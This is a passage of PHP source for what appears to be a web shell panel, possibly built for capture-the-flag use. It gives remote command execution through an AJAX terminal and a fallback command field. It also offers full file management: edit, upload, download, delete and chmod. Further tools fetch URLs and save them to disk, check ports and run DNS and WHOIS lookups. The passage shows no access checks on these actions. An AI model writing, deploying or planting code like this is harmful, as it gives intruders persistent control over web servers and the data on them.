    return run_raw_cmd($cmd, $workingDir);
}

// -------- AJAX TERMINAL ENDPOINT (REAL TERMINAL INTERACTION) --------
if (isset($_POST['ajax_cmd'])) {
    header('Content-Type: application/json; charset=utf-8');
    $command = trim($_POST['ajax_cmd']);
    $dir = get_val($_POST, 'ajax_cwd', $cwd);
    if (!is_dir($dir)) { $dir = $cwd; }
    if ($command === '') { http_response_code(400); echo json_encode(array('error' => 'Enter a command.')); exit; }
    if (preg_match('/^cd(?:\s+((?:\/d\s+)?(?:"[^"]*"|\'[^\']*\'|[^;&|<>\r\n]*)))?$/i', $command, $match)) {
        $target = isset($match[1]) ? trim($match[1]) : '';
        if (DIRECTORY_SEPARATOR === '\\' && strncasecmp($target, '/d ', 3) === 0) { $target = trim(substr($target, 3)); }
        if (strlen($target) >= 2 && (($target[0] === '"' && substr($target, -1) === '"') || ($target[0] === "'" && substr($target, -1) === "'"))) { $target = substr($target, 1, -1); }
        if ($target === '' || $target === '~') { $target = getenv('HOME') ?: (getenv('USERPROFILE') ?: $dir); }
        $absolute = substr($target, 0, 1) === '/' || substr($target, 0, 1) === '\\' || (strlen($target) > 1 && $target[1] === ':');
        $real = realpath($absolute ? $target : $dir . '/' . $target);
        $result = $real !== false && is_dir($real)
            ? array('output' => '[Changed directory to ' . $real . ']', 'cwd' => $real, 'exit_code' => 0)
            : array('output' => 'cd: no such directory: ' . $target, 'exit_code' => 1);
    } else {
        session_write_close();
        $result = try_exec($command, $dir);
    }
    echo json_encode($result, JSON_INVALID_UTF8_SUBSTITUTE);
    exit;
}

// -------- FILE I/O HELPERS --------
function read_file_content($path) {
    if (!@is_file($path)) { return false; }
    $content = '';
    $fp = @fopen($path, 'rb');
    if ($fp) {
        while (!feof($fp)) { $content .= fread($fp, 8192); }
        fclose($fp);
        return $content;
    }
    return false;
}

function write_file_content($path, $content) {
    if (!is_file($path) || is_link($path)) { return false; }
    $temporary = @tempnam(dirname($path), '.ctf-edit-');
    if ($temporary === false) { return false; }
    $written = @file_put_contents($temporary, $content, LOCK_EX);
    if ($written !== strlen($content)) { @unlink($temporary); return false; }
    @chmod($temporary, fileperms($path) & 0777);
    if (@rename($temporary, $path)) { return true; }
    @unlink($temporary);
    return false;
}

function copy_recursive($src, $dst) {
    if (is_link($src) || !available_path($dst)) { return false; }
    if (!is_dir($src)) { return is_file($src) && @copy($src, $dst); }
    if (!@mkdir($dst)) { return false; }
    $handle = @opendir($src);
    if (!$handle) { return false; }
    $ok = true;
    while (($name = readdir($handle)) !== false) {
        if ($name === '.' || $name === '..') { continue; }
        if (!copy_recursive($src . '/' . $name, $dst . '/' . $name)) { $ok = false; break; }
    }
    closedir($handle);
    return $ok;
}

function delete_recursive($path) {
    if (is_link($path) || !is_dir($path)) { return @unlink($path); }
    $handle = @opendir($path);
    if (!$handle) { return false; }
    $ok = true;
    while (($name = readdir($handle)) !== false) {
        if ($name === '.' || $name === '..') { continue; }
        if (!delete_recursive($path . '/' . $name)) { $ok = false; }
    }
    closedir($handle);
    return $ok && @rmdir($path);
}

function trash_root() {
    return panel_state_path('trash-' . substr(hash('sha256', __FILE__), 0, 20));
}

function trash_item($id) {
    if (!preg_match('/^[a-f0-9]{32}$/', $id)) { return false; }
    $root = trash_root();
    if (!is_dir($root) || is_link($root)) { return false; }
    $directory = $root . DIRECTORY_SEPARATOR . $id;
    if (!is_dir($directory) || is_link($directory) || is_link($directory . '/meta.json')) { return false; }
    $item = json_decode((string)@file_get_contents($directory . '/meta.json'), true);
    if (!is_array($item) || !isset($item['original'], $item['deleted_at'], $item['bytes']) || !is_string($item['original']) || strpos($item['original'], "\0") !== false || !is_int($item['deleted_at']) || !is_int($item['bytes']) || $item['bytes'] < 0) { return false; }
    if (!preg_match('~^(?:[A-Za-z]:[\\\\/]|/|\\\\\\\\)~', $item['original'])) { return false; }
    if (available_path($directory . '/item')) { return false; }
    $item['id'] = $id;
    $item['directory'] = $directory;
    $item['payload'] = $directory . '/item';
    return $item;
}

function trash_items() {
    $root = trash_root();
    if (!is_dir($root) || is_link($root)) { return array(); }
    $items = array();
    foreach (glob($root . '/*', GLOB_ONLYDIR) ?: array() as $directory) {
        $item = trash_item(basename($directory));
        if ($item) { $items[] = $item; }
    }
    usort($items, function($left, $right) { return $right['deleted_at'] <=> $left['deleted_at']; });
    return $items;
}

function path_bytes($path, &$bytes, $limit) {
    if (is_link($path)) { return true; }
    if (is_file($path)) { $bytes += filesize($path); return $bytes <= $limit; }
    $handle = @opendir($path);
    if (!$handle) { return false; }
    $ok = true;
    while (($name = readdir($handle)) !== false) {
        if ($name === '.' || $name === '..') { continue; }
        if (!path_bytes($path . '/' . $name, $bytes, $limit)) { $ok = false; break; }
    }
    closedir($handle);
    return $ok;
}

function recycle_path($path, &$reason) {
    global $TRASH_MAX_BYTES, $TRASH_MAX_ITEMS;
    $reason = 'Cannot recycle this path: missing, protected, or permission denied.';
    if (!can_delete_path($path)) { return false; }
    $items = trash_items();
    $used = array_sum(array_column($items, 'bytes'));
    $bytes = 0;
    if (count($items) >= $TRASH_MAX_ITEMS || !path_bytes($path, $bytes, $TRASH_MAX_BYTES - $used)) {
        $reason = 'Recycle Bin limit reached (100 MB / 200 items), or the source cannot be read. Original retained.';
        return false;
    }
    $root = trash_root();
    if (is_link($root) || (!is_dir($root) && !@mkdir($root, 0700))) { $reason = 'Recycle Bin storage unavailable. Original retained.'; return false; }
    $id = bin2hex(random_bytes(16));
    $directory = $root . '/' . $id;
    if (!@mkdir($directory, 0700)) { return false; }
    $original = is_link($path) ? realpath(dirname($path)) . DIRECTORY_SEPARATOR . basename($path) : realpath($path);
    $metadata = json_encode(array('original' => $original, 'deleted_at' => time(), 'bytes' => $bytes), JSON_INVALID_UTF8_SUBSTITUTE);
    if (@file_put_contents($directory . '/meta.json', $metadata, LOCK_EX) !== strlen($metadata)) { delete_recursive($directory); return false; }
    if (@rename($path, $directory . '/item')) { return true; }
    if (!is_link($path) && copy_recursive($path, $directory . '/item')) {
        if (delete_recursive($path)) { return true; }
        $reason = 'A full copy was retained in the Recycle Bin, but the original could not be fully removed.';
        return false;
    }
    delete_recursive($directory);
    $reason = 'Could not move this item to the Recycle Bin. Original retained.';
    return false;
}

function restore_trash($id, &$reason) {
    $item = trash_item($id);
    $reason = 'Restore failed: item unavailable, original destination already exists, or parent directory is missing.';
    if (!$item || !available_path($item['original']) || !is_dir(dirname($item['original']))) { return false; }
    $restored = @rename($item['payload'], $item['original']);
    if (!$restored && !is_link($item['payload'])) {
        if (!copy_recursive($item['payload'], $item['original'])) {
            $reason = 'Restore copy failed. Recycle Bin item retained; the destination may contain an incomplete copy. Compare it before retrying.';
            return false;
        }
        $restored = delete_recursive($item['payload']);
        if (!$restored) { $reason = 'The item was restored, but its Recycle Bin copy could not be completely removed.'; return false; }
    }
    if (!$restored) { return false; }
    @unlink($item['directory'] . '/meta.json');
    @rmdir($item['directory']);
    return true;
}

function preview_info($path) {
    if (!is_file($path) || !is_readable($path)) { return false; }
    $image = @getimagesize($path);
    if ($image && isset($image['mime']) && in_array($image['mime'], array('image/png', 'image/jpeg', 'image/gif', 'image/webp', 'image/bmp', 'image/avif'), true)) {
        return array('type' => 'image', 'mime' => $image['mime']);
    }
    $handle = @fopen($path, 'rb');
    if (!$handle) { return false; }
    $header = fread($handle, 5);
    fclose($handle);
    return $header === '%PDF-' ? array('type' => 'pdf', 'mime' => 'application/pdf') : false;
}

function stream_file($path, $mime, $inline = false, $name = null) {
    $handle = is_file($path) && is_readable($path) ? @fopen($path, 'rb') : false;
    if (!$handle) { http_response_code(404); exit('File unavailable.'); }
    $name = $name === null ? basename($path) : $name;
    $fallback = preg_replace('/[^A-Za-z0-9._-]/', '_', $name);
    header('Content-Type: ' . $mime);
    header('X-Content-Type-Options: nosniff');
    header('Content-Disposition: ' . ($inline ? 'inline' : 'attachment') . '; filename="' . $fallback . '"; filename*=UTF-8\'\'' . rawurlencode($name));
    header('Content-Length: ' . fstat($handle)['size']);
    if (session_status() === PHP_SESSION_ACTIVE) { session_write_close(); }
    fpassthru($handle);
    fclose($handle);
    exit;
}

function selected_zip_entry($zip, $path, $name, &$entries, &$bytes) {
    if (is_link($path) || strpbrk(basename($path), '\\/:') !== false || ++$entries > 5000) { return false; }
    if (is_file($path)) {
        $bytes += filesize($path);
        return $bytes <= 104857600 && $zip->addFile($path, $name);
    }
    if (!is_dir($path) || !$zip->addEmptyDir($name)) { return false; }
    $handle = @opendir($path);
    if (!$handle) { return false; }
    $ok = true;
    while (($child = readdir($handle)) !== false) {
        if ($child === '.' || $child === '..') { continue; }
        if (!selected_zip_entry($zip, $path . '/' . $child, $name . '/' . $child, $entries, $bytes)) { $ok = false; break; }
    }
    closedir($handle);
    return $ok;
}

function get_file_icon_info($name, $isDir) {
    if ($isDir) {
        return array('icon' => 'folder', 'class' => 'icon icon-dir');
    }
    $ext = strtolower(pathinfo($name, PATHINFO_EXTENSION));
    if ($ext === 'php' || $ext === 'phtml' || $ext === 'php5' || $ext === 'php7') {
        return array('icon' => 'file-code', 'class' => 'icon icon-php');
    }
    if (in_array($ext, array('html', 'htm', 'js', 'css', 'json', 'xml', 'sql', 'py', 'rb', 'java', 'c', 'cpp', 'h', 'cs', 'go', 'pl', 'sh'))) {
        return array('icon' => 'file-code-2', 'class' => 'icon icon-code');
    }
    if (in_array($ext, array('jpg', 'jpeg', 'png', 'gif', 'svg', 'webp', 'ico', 'bmp'))) {
        return array('icon' => 'file-image', 'class' => 'icon icon-img');
    }
    if (in_array($ext, array('zip', 'tar', 'gz', 'bz2', 'rar', '7z', 'tgz'))) {
        return array('icon' => 'file-archive', 'class' => 'icon icon-zip');
    }
    if (in_array($ext, array('txt', 'log', 'md', 'cfg', 'ini', 'conf', 'env', 'htaccess', 'passwd', 'shadow'))) {
        return array('icon' => 'file-text', 'class' => 'icon icon-txt');
    }
    if (in_array($ext, array('exe', 'bat', 'sh', 'cmd', 'ps1', 'bin', 'dll', 'so', 'elf', 'cgi'))) {
        return array('icon' => 'terminal', 'class' => 'icon icon-exe');
    }
    return array('icon' => 'file', 'class' => 'icon icon-file');
}

function render_breadcrumbs($cwd) {
    $normalized = str_replace('\\', '/', $cwd);
    $parts = explode('/', trim($normalized, '/'));
    $html = '<div class="path-bar">';
    $html .= '<i data-lucide="folder-tree" class="icon" style="color:var(--yellow);"></i> <span class="info-label">PATH:</span> ';
    
    $isWinDrive = (isset($parts[0]) && strlen($parts[0]) === 2 && substr($parts[0], 1, 1) === ':');
    $buildPath = substr($normalized, 0, 2) === '//' ? '//' : '';
    
    if (substr($normalized, 0, 1) === '/' && substr($normalized, 0, 2) !== '//') {
        $buildPath = '/';
        $html .= '<a href="?d=/" class="path-segment">/</a>';
    }
    
    foreach ($parts as $idx => $part) {
        if ($part === '') continue;
        if ($idx === 0 && $isWinDrive) {
            $buildPath = $part;
        } else {
            $buildPath .= ($buildPath === '' || substr($buildPath, -1) === '/' ? '' : '/') . $part;
        }
        $target = $buildPath;
        if ($isWinDrive && strpos($target, '/') === false) {
            $target .= '/';
        }
        $html .= '<a href="?d=' . hh(rawurlencode($target)) . '" class="path-segment">' . hh($part) . '</a>';
        if ($idx < count($parts) - 1) {
            $html .= '<span class="path-sep">/</span>';
        }
    }
    $html .= '</div>';
    return $html;
}

// -------- ACTIONS --------
$msg = $invalidCwd ? 'Directory not found or unavailable: ' . $_GET['d'] : '';
$msgIsError = $invalidCwd;
if ($_SERVER['REQUEST_METHOD'] === 'GET' && isset($_SESSION['upload_notice'])) {
    $msg = $_SESSION['upload_notice']['message'];
    $msgIsError = $_SESSION['upload_notice']['error'];
    unset($_SESSION['upload_notice']);
}

// copy file/folder
if (isset($_POST['cp_from'], $_POST['cp_to'])) {
    $ok = copy_destination_valid($_POST['cp_from'], $_POST['cp_to']) && copy_recursive($_POST['cp_from'], $_POST['cp_to']);
    set_message($ok, 'Copied: ' . $_POST['cp_from'] . ' -> ' . $_POST['cp_to'], 'Copy failed: check the source, destination, and permissions. Existing paths are never overwritten; a failed directory copy may be incomplete.');
}

// move file/folder
if (isset($_POST['mv_from'], $_POST['mv_to'])) {
    $ok = copy_destination_valid($_POST['mv_from'], $_POST['mv_to']) && @rename($_POST['mv_from'], $_POST['mv_to']);
    set_message($ok, 'Moved: ' . $_POST['mv_from'] . ' -> ' . $_POST['mv_to'], 'Move failed: source unavailable, destination exists, or permission denied.');
}

if (isset($_POST['download_selected'])) {
    $selected = isset($_POST['selected']) && is_array($_POST['selected']) ? array_unique($_POST['selected']) : array();
    $temporary = class_exists('ZipArchive') && $selected ? @tempnam(panel_temp_dir(), 'ctf-selected-') : false;
    $ok = false;
    if ($temporary) {
        register_shutdown_function(function() use ($temporary) { @unlink($temporary); });
        $zip = new ZipArchive();
        if ($zip->open($temporary, ZipArchive::OVERWRITE) === true) {
            $ok = true; $entries = 0; $bytes = 0; $names = array();
            foreach ($selected as $path) {
                $real = realpath($path);
                $name = $real ? basename($real) : '';
                $key = DIRECTORY_SEPARATOR === '\\' ? strtolower($name) : $name;
                $parentPath = $real ? realpath(dirname($real)) : false;
                $sameParent = DIRECTORY_SEPARATOR === '\\' ? strcasecmp((string)$parentPath, $cwd) === 0 : $parentPath === $cwd;
                if (!$real || is_link($path) || !$sameParent || isset($names[$key]) || strpbrk($name, '\\/:') !== false || !selected_zip_entry($zip, $real, $name, $entries, $bytes)) { $ok = false; break; }
                $names[$key] = true;
            }
            $closed = $zip->close();
            $ok = $ok && $closed;
        }
    }
    if ($ok) { stream_file($temporary, 'application/zip', false, 'selected-files.zip'); }
    set_message(false, '', 'Selected ZIP failed: select existing items from this directory; ZIP support is required. Symlinks, duplicate names, and archives over 5000 entries / 100 MB are rejected.');
}

if (isset($_POST['restore_item'])) {
    $reason = '';
    $ok = restore_trash($_POST['restore_item'], $reason);
    set_message($ok, 'Restored to the original location.', $reason);
}
if (isset($_POST['purge_item'])) {
    $item = trash_item($_POST['purge_item']);
    $ok = $item && delete_recursive($item['payload']);
    if ($ok) { @unlink($item['directory'] . '/meta.json'); @rmdir($item['directory']); }
    set_message($ok, 'Recycle Bin item permanently removed.', 'Could not permanently remove this Recycle Bin item.');
}

// delete
if (isset($_GET['del'])) { set_message(false, '', 'Deletion requires the Delete button and a valid session token.'); }
if (isset($_POST['delete_path'])) {
    $path = $_POST['delete_path'];
    $reason = '';
    $ok = recycle_path($path, $reason);
    set_message($ok, 'Moved to Recycle Bin: ' . $path, $reason);
}
if (isset($_POST['bulk_delete'])) {
    $selected = isset($_POST['selected']) && is_array($_POST['selected']) ? array_unique($_POST['selected']) : array();
    $deleted = 0;
    $failures = array();
    foreach ($selected as $path) {
        $reason = '';
        if (recycle_path($path, $reason)) { $deleted++; }
        else { $failures[] = basename($path) . ': ' . $reason; }
    }
    set_message(count($selected) > 0 && $deleted === count($selected), 'Moved ' . $deleted . ' selected items to Recycle Bin.', 'Moved ' . $deleted . ' of ' . count($selected) . ' selected items to Recycle Bin. ' . implode(' ', $failures));
}

// rename
if (isset($_POST['rn_from'], $_POST['rn_to'])) {
    $ok = copy_destination_valid($_POST['rn_from'], $_POST['rn_to']) && @rename($_POST['rn_from'], $_POST['rn_to']);
    set_message($ok, 'Renamed successfully', 'Rename failed: source missing, destination exists, or permission denied.');
}

// save edit
if (isset($_POST['edit_path']) && isset($_POST['edit_content'])) {
    $revision = is_file($_POST['edit_path']) && !is_link($_POST['edit_path']) ? @hash_file('sha256', $_POST['edit_path']) : false;
    if (!$revision || !isset($_POST['edit_revision']) || !hash_equals($revision, $_POST['edit_revision'])) {
        $msg = 'Save blocked: the file changed elsewhere or is unavailable. Your edited text is retained below. Open the current file in another tab and compare before saving again.';
        $msgIsError = true;
    } elseif (write_file_content($_POST['edit_path'], $_POST['edit_content'])) {
        $msg = 'Saved: ' . $_POST['edit_path'];
    } else {
        $msg = 'Save failed: file unavailable, symlink, or permission denied. Original file retained.';
        $msgIsError = true;
    }
}

// create multiple directories
if (isset($_POST['mkdirs']) && $_POST['mkdirs'] !== '') {
    $paths = array_filter(array_map('trim', explode(',', $_POST['mkdirs'])), 'strlen');
    $created = 0;
    foreach ($paths as $path) { if (@mkdir($cwd . '/' . $path, 0755, true)) { $created++; } }
    set_message(count($paths) > 0 && $created === count($paths), 'Created ' . $created . ' directories.', 'Created ' . $created . ' of ' . count($paths) . ' directories. Check existing paths and permissions.');
}

// touch file
if (isset($_POST['touch']) && $_POST['touch'] !== '') {
    $path = $cwd . '/' . $_POST['touch'];
    if (is_file($path) && !is_link($path)) {
        $ok = @touch($path);
    } else {
        $handle = available_path($path) ? @fopen($path, 'x') : false;
        $ok = $handle !== false;
        if ($handle) { fclose($handle); }
    }
    set_message($ok, 'Touched: ' . $_POST['touch'], 'Touch failed: path unavailable or permission denied.');
}

// search files
if (isset($_POST['search_name']) && $_POST['search_name'] !== '') {
    $searchResults = array();
    search_files($cwd, $_POST['search_name'], false, $searchResults);
}

// search file contents
if (isset($_POST['search_content']) && $_POST['search_content'] !== '') {
    $contentResults = array();
    search_files($cwd, $_POST['search_content'], true, $contentResults);
}

// zip directory
if (isset($_POST['zip_path'])) {
    $source = realpath($_POST['zip_path']);
    $ok = false;
    $zipPath = $source ? dirname($source) . '/' . basename($source) . '.zip' : '';
    if (class_exists('ZipArchive') && $source && is_dir($source) && !is_link($_POST['zip_path']) && available_path($zipPath)) {
        $zip = new ZipArchive();
        if ($zip->open($zipPath, ZipArchive::CREATE | ZipArchive::EXCL) === true) {
            $ok = $zip->addEmptyDir(basename($source)) && zip_directory($zip, $source, basename($source));
            $closed = $zip->close();
            $ok = $ok && $closed;
            if (!$ok) { @unlink($zipPath); }
        }
    }
    set_message($ok, 'Zipped: ' . basename($zipPath), 'ZIP failed: check ZIP extension, source permissions, symlinks, and existing destination.');
}

// unzip
if (isset($_POST['unzip_path'])) {
    $archive = $_POST['unzip_path'];
    $destination = dirname($archive) . '/' . pathinfo($archive, PATHINFO_FILENAME) . '-extracted';
    $ok = false;
    $reason = 'ZIP extension unavailable, invalid archive, or destination already exists.';
    if (class_exists('ZipArchive') && is_file($archive) && available_path($destination)) {
        $zip = new ZipArchive();
        if ($zip->open($archive) === true) {
            $valid = $zip->numFiles <= 5000;
            $bytes = 0;
            for ($i = 0; $i < $zip->numFiles && $valid; $i++) {
                $entry = $zip->statIndex($i);
                $name = str_replace('\\', '/', $entry['name']);
                $bytes += $entry['size'];
                $system = 0; $attributes = 0;
                $zip->getExternalAttributesIndex($i, $system, $attributes);
                $valid = $name !== '' && strpos($name, "\0") === false && $name[0] !== '/' && strpos($name, ':') === false && !in_array('..', explode('/', $name), true) && (($attributes >> 16) & 0170000) !== 0120000 && $bytes <= 104857600;
            }
            if ($valid) { $ok = @mkdir($destination) && $zip->extractTo($destination); }
            else { $reason = 'Unsafe archive paths, symlinks, or archive exceeds 5000 entries / 100 MB.'; }
            $zip->close();
        }
    }
    set_message($ok, 'Unzipped to: ' . $destination, 'Unzip failed: ' . $reason . ' A failed extraction may be incomplete.');
}

// chmod
if (isset($_POST['chmod_path'], $_POST['chmod_val'])) {
    $ok = preg_match('/^[0-7]{3,4}$/', $_POST['chmod_val']) === 1 && !is_link($_POST['chmod_path']) && @chmod($_POST['chmod_path'], octdec($_POST['chmod_val']));
    set_message($ok, DIRECTORY_SEPARATOR === '\\' ? 'Permissions updated (Windows read-only flag; not NTFS ACLs).' : 'Permissions updated', 'Permission update failed: invalid octal mode, missing path, or permission denied.');
}

// upload
if ($isAjaxUpload && $invalidCwd) {
    http_response_code(400);
    header('Content-Type: application/json; charset=utf-8');
    echo json_encode(array('error' => 'Upload directory is unavailable. Refresh the page.'), JSON_INVALID_UTF8_SUBSTITUTE);
    exit;
}
if (isset($_FILES['upload'])) {
    $files = $_FILES['upload'];
    $messages = array();
    $failed = false;
    if (!isset($files['name'], $files['error'], $files['tmp_name']) || !is_array($files['name']) || !is_array($files['error']) || !is_array($files['tmp_name'])) {
        set_message(false, '', 'Select files using the refreshed upload form.');
    } else {
        foreach ($files['name'] as $index => $name) {
            if (!is_string($name) || $name === '' || strpos($name, "\0") !== false || !isset($files['error'][$index], $files['tmp_name'][$index]) || !is_int($files['error'][$index]) || !is_string($files['tmp_name'][$index])) { $failed = true; $messages[] = 'Invalid upload or no file selected.'; continue; }
            $destination = $cwd . '/' . basename($name);
            if ($files['error'][$index] !== UPLOAD_ERR_OK) {
                $failed = true; $messages[] = 'Upload failed for ' . basename($name) . ' (PHP upload error ' . $files['error'][$index] . ').';
            } elseif (!available_path($destination)) {
                $failed = true; $messages[] = 'Not uploaded: ' . basename($name) . ' already exists.';
            } elseif (!@move_uploaded_file($files['tmp_name'][$index], $destination)) {
                $failed = true; $messages[] = 'Upload failed for ' . basename($name) . ': permission denied.';
            } else { $messages[] = 'Uploaded: ' . basename($name); }
        }
        if ($isAjaxUpload && isset($_POST['upload_count']) && (int)$_POST['upload_count'] !== count($files['name'])) { $failed = true; $messages[] = 'Some files were not received; the server file-count limit may have been exceeded.'; }
        set_message(!$failed && count($messages) > 0, implode(' ', $messages), implode(' ', $messages));
    }
}
if ($isAjaxUpload) {
    if (!isset($_FILES['upload'])) { set_message(false, '', 'No files received. Check the server upload limits and select files again.'); }
    header('Content-Type: application/json; charset=utf-8');
    $_SESSION['upload_notice'] = array('message' => $msg, 'error' => $msgIsError);
    echo json_encode(array('ok' => !$msgIsError, 'message' => $msg), JSON_INVALID_UTF8_SUBSTITUTE);
    exit;
}

// new file / dir
if (isset($_POST['newfile']) && $_POST['newfile'] !== '') {
    $path = $cwd . '/' . $_POST['newfile'];
    $handle = available_path($path) ? @fopen($path, 'x') : false;
    $ok = $handle !== false;
    if ($handle) { fclose($handle); }
    set_message($ok, 'File created: ' . $_POST['newfile'], 'File not created: destination exists or permission denied. Existing contents were not changed.');
}
if (isset($_POST['newdir']) && $_POST['newdir'] !== '') {
    set_message(@mkdir($cwd . '/' . $_POST['newdir']), 'Directory created: ' . $_POST['newdir'], 'Directory not created: already exists or permission denied.');
}

// network & utility tools
$toolResults = array();
function ui_tool_result($title, $callback) {
    try {
        return array('title' => $title, 'ok' => true, 'text' => $callback());
    } catch (ShellApiError $error) {
        return array('title' => $title, 'ok' => false, 'text' => $error->errorName . ': ' . $error->getMessage());
    }
}
function ui_tool_clip($text, $limit = 100000) {
    return strlen($text) > $limit ? substr($text, 0, $limit) . "\n\n[Showing the first " . $limit . ' characters.]' : $text;
}
function ui_tool_path($value, $cwd) {
    return preg_match('~^(?:[A-Za-z]:[\\\\/]|[/\\\\])~', $value) ? $value : $cwd . '/' . $value;
}
if (isset($_POST['tool_http_url']) && $_POST['tool_http_url'] !== '') {
    $toolResults[] = ui_tool_result('HTTP Request', function () use ($cwd) {
        $methods = array('GET', 'POST', 'PUT', 'DELETE', 'HEAD');
        $method = strtoupper(get_val($_POST, 'tool_http_method', 'GET'));
        if (!in_array($method, $methods, true)) { $method = 'GET'; }
        $headers = array();
        foreach (preg_split('/\r\n|\r|\n/', get_val($_POST, 'tool_http_headers', '')) as $line) {
            if (trim($line) !== '') { $headers[] = trim($line); }
        }
        $save = trim(get_val($_POST, 'tool_http_save', ''));
        $result = tool_http_request($_POST['tool_http_url'], $method, $headers, get_val($_POST, 'tool_http_body', ''), $save === '' ? null : ui_tool_path($save, $cwd), 15);
        $lines = array($result['method'] . ' ' . $result['url'] . ' -> ' . $result['status'] . ' ' . $result['status_text'] . ' (' . format_size($result['body_bytes']) . ', ' . $result['elapsed_ms'] . ' ms)');
        foreach ($result['headers'] as $name => $value) { $lines[] = $name . ': ' . $value; }
        $lines[] = '';
        if ($result['saved_path'] !== null) { $lines[] = 'Saved to ' . $result['saved_path']; }
        else { $lines[] = ui_tool_clip((string)$result['body']); }
        if ($result['truncated']) { $lines[] = '[Response truncated at the 1 MB limit.]'; }
        if ($result['timed_out']) { $lines[] = '[The connection timed out.]'; }
        return implode("\n", $lines);
    });
}
if (isset($_POST['tool_dns_host']) && $_POST['tool_dns_host'] !== '') {
    $toolResults[] = ui_tool_result('DNS Lookup', function () {
        $types = array('A', 'AAAA', 'MX', 'NS', 'TXT', 'CNAME', 'SOA', 'ALL');
        $type = get_val($_POST, 'tool_dns_type', 'ALL');
        if (!in_array($type, $types, true)) { $type = 'ALL'; }
        $result = tool_dns_lookup($_POST['tool_dns_host'], $type);
        $lines = array($result['host'] . ' (' . $result['type'] . ')');
        if ($result['resolved_ip'] !== null) { $lines[] = 'Resolved IP: ' . $result['resolved_ip']; }
        if ($result['reverse_hostname'] !== null) { $lines[] = 'Reverse hostname: ' . $result['reverse_hostname']; }
        $lines[] = 'Records: ' . $result['record_count'];
        foreach ($result['records'] as $record) {
            $detail = array();
            foreach ($record as $key => $value) {
                if ($key === 'type' || $key === 'class') { continue; }
                $detail[] = $key . '=' . (is_array($value) ? implode(',', $value) : $value);
            }
            $lines[] = '  ' . (isset($record['type']) ? $record['type'] : '?') . ' ' . implode(' ', $detail);
        }
        if (!$result['records']) { $lines[] = '  No records found.'; }
        return implode("\n", $lines);
    });
}
if (isset($_POST['tool_port_host']) && $_POST['tool_port_host'] !== '') {
    $toolResults[] = ui_tool_result('Port Check', function () {
        $ports = array();
        foreach (preg_split('/[\s,]+/', get_val($_POST, 'tool_port_list', '')) as $piece) {
            if ($piece === '' || !ctype_digit($piece)) { continue; }
            $port = (int)$piece;
            if ($port >= 1 && $port <= 65535 && !in_array($port, $ports, true)) { $ports[] = $port; }
            if (count($ports) === 20) { break; }
        }
        if (!$ports) { api_fail(400, 'invalid_arguments', 'Enter between 1 and 20 port numbers.'); }
        $result = tool_port_check($_POST['tool_port_host'], $ports, 3);
        $lines = array($result['host'] . ': ' . $result['open_count'] . ' open, ' . $result['closed_count'] . ' closed');
        foreach ($result['results'] as $entry) {
            $lines[] = '  ' . $entry['port'] . '  ' . ($entry['open'] ? 'OPEN' : 'closed (' . $entry['error'] . ')') . '  ' . $entry['elapsed_ms'] . ' ms';
        }
        return implode("\n", $lines);
    });
}
if (isset($_POST['tool_whois_query']) && $_POST['tool_whois_query'] !== '') {
    $toolResults[] = ui_tool_result('WHOIS', function () {
        $result = tool_whois($_POST['tool_whois_query'], get_val($_POST, 'tool_whois_server', ''));
        $lines = array('Query: ' . $result['query'], 'Server: ' . $result['server']);
        if ($result['referral'] !== null) { $lines[] = 'Referral: ' . $result['referral']; }
        $lines[] = '';
        $lines[] = $result['text'] === '' ? 'No response.' : ui_tool_clip($result['text']);
        return implode("\n", $lines);
    });
}
if (isset($_POST['tool_hash_run'])) {
    $toolResults[] = ui_tool_result('Hash', function () use ($cwd) {
        $algorithms = array('md5', 'sha1', 'sha256', 'sha512', 'crc32b');
        $algorithm = get_val($_POST, 'tool_hash_algorithm', 'sha256');
        if (!in_array($algorithm, $algorithms, true)) { $algorithm = 'sha256'; }
        $file = trim(get_val($_POST, 'tool_hash_file', ''));
        if ($file !== '') {
            $result = tool_hash($algorithm, 'file', '', ui_tool_path($file, $cwd));
            return strtoupper($result['algorithm']) . ' ' . $result['path'] . ' (' . format_size($result['size']) . ')' . "\n" . $result['hash'];
        }
        $result = tool_hash($algorithm, 'text', get_val($_POST, 'tool_hash_text', ''), null);
        return strtoupper($result['algorithm']) . ' text (' . format_size($result['size']) . ')' . "\n" . $result['hash'];
    });
}
if (isset($_POST['tool_transform_run'])) {
    $toolResults[] = ui_tool_result('Transform', function () {
        $operations = array('base64_encode', 'base64_decode', 'url_encode', 'url_decode', 'hex_encode', 'hex_decode', 'html_entities', 'json_pretty', 'json_minify');
        $operation = get_val($_POST, 'tool_transform_operation', 'base64_encode');
        if (!in_array($operation, $operations, true)) { api_fail(400, 'invalid_operation', 'Unsupported operation.'); }
        $result = tool_transform($operation, get_val($_POST, 'tool_transform_text', ''));
        return $result['operation'] . ' (' . $result['input_bytes'] . ' bytes in, ' . $result['output_bytes'] . ' bytes out)' . "\n\n" . ui_tool_clip($result['output']);
    });
}

if (isset($_GET['preview'])) {
    $preview = preview_info($_GET['preview']);
    if (!$preview) { http_response_code(415); exit('Preview supports verified raster images and PDFs only. Use Download for other files.'); }
    header("Content-Security-Policy: sandbox allow-scripts; default-src 'none'; frame-ancestors 'self'");
    stream_file($_GET['preview'], $preview['mime'], true);
}
if (isset($_GET['dl'])) { stream_file($_GET['dl'], 'application/octet-stream'); }

// fallback post cmd
$cmdOut = '';
if (isset($_POST['cmd']) && $_POST['cmd'] !== '') {
    $cmdResult = try_exec($_POST['cmd'], $cwd);
    $cmdOut = $cmdResult['output'];
}

// edit view
if (isset($_GET['edit'])) {
    $ef = $_GET['edit'];
    $content = read_file_content($ef);
    $canEdit = $content !== false && !is_link($ef);
    $initialContent = $content === false ? '' : $content;
    $editRevision = $canEdit ? hash('sha256', $content) : '';
    $languages = array('php'=>'php', 'phtml'=>'php', 'js'=>'javascript', 'ts'=>'typescript', 'css'=>'css', 'html'=>'xml', 'htm'=>'xml', 'xml'=>'xml', 'json'=>'json', 'py'=>'python', 'sql'=>'sql', 'sh'=>'bash', 'md'=>'markdown', 'yml'=>'yaml', 'yaml'=>'yaml', 'ini'=>'ini', 'java'=>'java', 'c'=>'c', 'cpp'=>'cpp');
    $language = get_val($languages, strtolower(pathinfo($ef, PATHINFO_EXTENSION)), '');
    if (!$canEdit) { $content = ''; $msg = 'Cannot edit this file: unreadable, missing, or symlink.'; $msgIsError = true; }
    if (isset($_POST['edit_content']) && $msgIsError) { $content = $_POST['edit_content']; $editRevision = get_val($_POST, 'edit_revision', ''); }
    echo '<!DOCTYPE html><html><head><title>Edit - ' . hh(basename($ef)) . '</title>';
    echo '<script src="https://cdnjs.cloudflare.com/ajax/libs/highlight.js/11.11.1/highlight.min.js"></script>';
